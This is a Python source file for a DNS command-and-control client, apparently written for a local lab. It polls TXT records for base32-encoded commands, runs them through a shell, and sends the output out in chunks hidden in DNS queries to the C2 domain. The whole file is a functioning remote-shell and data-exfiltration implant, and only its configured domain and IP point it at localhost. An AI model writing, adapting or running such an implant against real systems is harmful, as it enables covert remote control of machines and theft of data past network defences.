# ---------- client.py ----------
import base64, string, subprocess, time
import dns.resolver, dns.message, dns.query
import secrets

C2_DOMAIN   = "c2lab.local."          # Own Domain that has NS Server
NS_IP       = "127.0.0.1"            # IP of C2_DNS Server
POLL_SEC    = 10

AGENT_ID = ''.join(secrets.SystemRandom().choices(string.ascii_lowercase+string.digits, k=6))

def query_txt(name):
    m = dns.message.make_query(name, "TXT")
    r = dns.query.udp(m, NS_IP, port=5376 ,timeout=3)
    if r.answer:
        return ''.join([txt.to_text().strip('"') for txt in r.answer[0].items])
    return ""

def send_chunk(chunk):
    # <chunk>.<agent>.out.c2lab.local.
    qname = f"{chunk}.{AGENT_ID}.out.{C2_DOMAIN}"
    m = dns.message.make_query(qname, "A")   # A Record enough
    try:
        dns.query.udp(m, NS_IP, port=5376, timeout=3)
    except Exception:
        pass      # NXDOMAIN not important

def exfiltrate(b32msg):
    CHUNK = 50
    for i in range(0, len(b32msg), CHUNK):
        send_chunk(b32msg[i:i+CHUNK])
        time.sleep(0.1)
    send_chunk("done")          # END Signal

def main():
    print(f"[+] Agent {AGENT_ID} started")
    while True:
        qname = f"{AGENT_ID}.cmd.{C2_DOMAIN}"
        b32cmd = query_txt(qname)
        if b32cmd:
            try:
                cmd = base64.b32decode(b32cmd).decode()
            except Exception:
                cmd = ""
            if cmd:
                print(f"[>] Got command: {cmd}")
                try:
                    output = subprocess.check_output(cmd, shell=True,
                                                     stderr=subprocess.STDOUT, timeout=30)
                except subprocess.CalledProcessError as e:
                    output = e.output
                except Exception as e:
                    output = str(e).encode()
                b32out = base64.b32encode(output).decode()
                exfiltrate(b32out)
        time.sleep(POLL_SEC)

if __name__ == "__main__":
    main()
